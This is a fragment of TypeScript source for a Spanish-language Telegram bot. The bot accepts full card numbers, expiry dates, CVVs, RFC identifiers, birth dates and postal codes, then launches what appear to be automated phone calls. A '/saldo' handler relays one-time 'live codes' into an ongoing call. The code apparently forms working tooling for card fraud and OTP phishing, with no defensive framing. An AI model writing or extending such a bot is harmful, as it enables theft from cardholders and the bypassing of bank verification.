          "❌ No pude leer la fecha de nacimiento (RFC/CURP).\n\n" +
          "Podés pegar el bloque con etiquetas *o* una línea en formato simplificado:\n" +
          "`tarjeta/mm/aa/CVV RFC [CP]`",
          { parse_mode: "Markdown" },
        );
        return;
      }

      wizard.birthDate  = parsed.birthDate;
      wizard.age        = parsed.age;
      wizard.postalCode = parsed.postalCode;
      wizard.rfc        = parsed.rfc;

      if (cardLine) {
        wizard.card   = cardLine.card;
        wizard.expiry = cardLine.expiry;
        wizard.cvv    = cardLine.cvv;
      } else if (parsed.card) {
        wizard.card = parsed.card;
      }

      const summary = `✅ *Datos leídos:*\n` +
        (wizard.card ? `  💳 Tarjeta: \`****${wizard.card.slice(-4)}\`\n` : "") +
        `  🎂 Nacimiento: \`${wizard.birthDate}\`\n` +
        `  🔢 Edad: \`${wizard.age}\`\n` +
        `  📮 CP: \`${wizard.postalCode}\`\n\n`;

      if (wizard.expiry && wizard.cvv) {
        await ctx.reply(summary.trim(), { parse_mode: "Markdown" });
        await launchClave();
      } else {
        await ctx.reply(summary + CLAVE_STEP_PROMPT["cardData"], { parse_mode: "Markdown" });
        wizard.step = "cardData";
      }
      return;
    }

    // CARDDATA: validar y lanzar
    const error = validateClaveStep(wizard.step, text);
    if (error) {
      await ctx.reply(error, { parse_mode: "Markdown" });
      return;
    }

    if (wizard.step === "cardData") {
      const cardLine = parseCardLine(text)!;
      wizard.card   = cardLine.card;
      wizard.expiry = cardLine.expiry;
      wizard.cvv    = cardLine.cvv;
      await launchClave();
      return;
    }

    return;
  }

  // --- Código en vivo para /saldo ---
  if (/^\d{4,8}$/.test(text)) {
    const pending = await findCallAwaitingLiveCode(chatId);
    if (pending) {
      const state = (pending.questionState as SaldoLiveCodeState | null) ?? {};
      await db
        .update(callLogsTable)
        .set({ questionState: { ...state, liveCode: { ...state.liveCode!, value: text } } as any })
        .where(eq(callLogsTable.id, pending.id));
      await ctx.reply("✅ Código recibido, lo mando a la llamada (puede tardar unos segundos).");
      return;
    }
  }

  await ctx.reply("No entendí ese mensaje. Enviá /help para ver los comandos.");
});

bot.catch((err, ctx) => {
  logger.error({ err, updateType: ctx.updateType }, "telegram bot error");
});